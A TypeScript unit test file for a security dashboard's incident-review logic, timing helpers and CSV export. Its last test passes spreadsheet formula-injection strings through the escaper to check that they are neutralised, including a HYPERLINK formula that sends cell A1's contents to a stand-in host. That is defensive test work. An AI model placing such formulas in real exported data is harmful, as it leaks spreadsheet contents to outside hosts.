// SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
// Unit tests for src/store/review.ts (which incidents ask for a person), timing.ts and csv.ts.
// review.ts keeps its state between calls, so its tests depend on their order.
// Run: npm run test:unit
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { AGAIN_AFTER_S, needsReview, noteAcks, rememberAck, statusText } from '../../src/store/review.ts';
import { atMostEvery, namesNew, newestOnly } from '../../src/store/timing.ts';
import { csvCell } from '../../src/store/csv.ts';

const row = (status: string, ts = 1000, threat_score = 0.5, device_ip = '198.51.100.7') => ({ device_ip, ts, status, threat_score });

test('an open incident asks, a resolved or closed one does not', () => {
  assert.equal(needsReview(row('open')), true);
  assert.equal(needsReview(row('resolved')), false);
  assert.equal(needsReview(row('closed')), false);
});

test('an acknowledged source stays quiet until it is still active after an hour, or gets worse', () => {
  rememberAck(row('open'));
  assert.equal(needsReview(row('acknowledged')), false);
  assert.equal(needsReview(row('acknowledged', 1000 + AGAIN_AFTER_S)), false);
  assert.equal(needsReview(row('acknowledged', 1001 + AGAIN_AFTER_S)), true);
  assert.equal(needsReview(row('acknowledged', 1001, 0.8)), true);
  assert.equal(statusText(row('acknowledged')), 'acknowledged');
  assert.equal(statusText(row('acknowledged', 1001, 0.8)), 'acknowledged, active again');
});

test('an acknowledgement made in another browser counts from the first time this one sees it', () => {
  const other = row('acknowledged', 5000, 0.4, '198.51.100.8');
  assert.equal(needsReview(other), false);
  noteAcks([other]);
  assert.equal(needsReview({ ...other, ts: 5001 + AGAIN_AFTER_S }), true);
});

test('after a restart the device calls the source open again, and the old acknowledgement is forgotten', () => {
  noteAcks([row('open', 9000)]);
  noteAcks([row('acknowledged', 9000 + AGAIN_AFTER_S)]);
  assert.equal(needsReview(row('acknowledged', 9000 + AGAIN_AFTER_S)), false);
});

test('atMostEvery runs at once, and turns a burst into one more run', async () => {
  let n = 0;
  const f = atMostEvery(40, () => { n++; });
  for (let i = 0; i < 5; i++) f();
  assert.equal(n, 1);
  await new Promise((r) => setTimeout(r, 70));
  assert.equal(n, 2);
});

test('namesNew: a stream that repeats what the list holds names nothing new', () => {
  const d = (n: number, ts = 1000 + n) => ({ id: `det:heqk:${n}`, ts });
  const held = [d(9), d(8), d(7), d(6), d(5), d(4)];
  assert.equal(namesNew(held, [d(9), d(8), d(7), d(6), d(5)]), false, 'its newest five, all of them held');
  assert.equal(namesNew(held, []), false, 'nothing named');
  assert.equal(namesNew(held, [d(10), d(9), d(8), d(7), d(6)]), true, 'one more');
  assert.equal(namesNew([], [d(1)]), true, 'a list that holds nothing yet');
  assert.equal(namesNew(held, [d(9, 5000)]), true, 'the same number at another time: the device restarted and numbers afresh');
  assert.equal(namesNew(held, [d(9, 1009)]), false, 'the same number at the same time is the same record');
});

test('newestOnly: only the last request may write its answer', () => {
  const newest = newestOnly();
  const first = newest(), second = newest();
  assert.equal(first(), false);
  assert.equal(second(), true);
});

test('a cell never becomes a formula, and keeps its quotes, commas and line breaks', () => {
  for (const [text, cell] of [['laptop', 'laptop'], ['a,b', '"a,b"'], ['say "hi"', '"say ""hi"""'], ['a\nb', '"a\nb"'], ['a\rb', '"a\rb"'],
    ['=1+1', "'=1+1"], ['+49', "'+49"], ['-x', "'-x"], ['@x', "'@x"], ['\tx', "'\tx"], ['\r=1', '"\'\r=1"'],
    ['=HYPERLINK("http://example.test/?"&A1,"open")', '"\'=HYPERLINK(""http://example.test/?""&A1,""open"")"']]) assert.equal(csvCell(text), cell);
});
